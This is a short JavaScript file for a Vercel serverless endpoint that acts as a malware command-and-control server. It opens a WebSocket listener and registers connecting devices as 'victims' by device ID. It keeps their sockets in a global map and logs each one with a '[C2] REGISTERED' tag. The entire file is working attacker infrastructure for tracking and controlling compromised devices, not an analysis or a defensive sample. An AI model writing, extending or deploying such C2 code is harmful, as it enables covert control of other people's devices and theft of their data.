// api/ws.js
import { WebSocketServer } from 'ws';

export default function handler(req, res) {
  // This is a workaround to attach a WebSocket server to Vercel's server
  if (!global.__wss) {
    global.__wss = new WebSocketServer({ noServer: true });
    
    // Store victims in global scope to persist across requests
    if (!global.__victims) {
      global.__victims = new Map();
    }
    
    global.__wss.on('connection', (ws, request) => {
      ws.on('message', (message) => {
        const msg = JSON.parse(message);
        if (msg.type === 'register') {
          const existing = global.__victims.get(msg.deviceId) || { lastSeen: Date.now(), data: {} };
          existing.ws = ws;
          global.__victims.set(msg.deviceId, existing);
          console.log(`[C2] REGISTERED: ${msg.deviceId}`);
        }
      });
      
      ws.on('close', () => {
        for (const [id, v] of global.__victims) {
          if (v.ws === ws) delete v.ws;
        }
      });
    });
  }
  
  // Handle WebSocket upgrade
  if (req.headers['upgrade'] === 'websocket') {
    global.__wss.handleUpgrade(req, req.socket, {}, (ws) => {
      global.__wss.emit('connection', ws, req);
    });
    return;
  }
  
  // If it's not a WebSocket request, return a simple JSON
  res.status(200).json({ status: 'ws_endpoint_active' });
            }
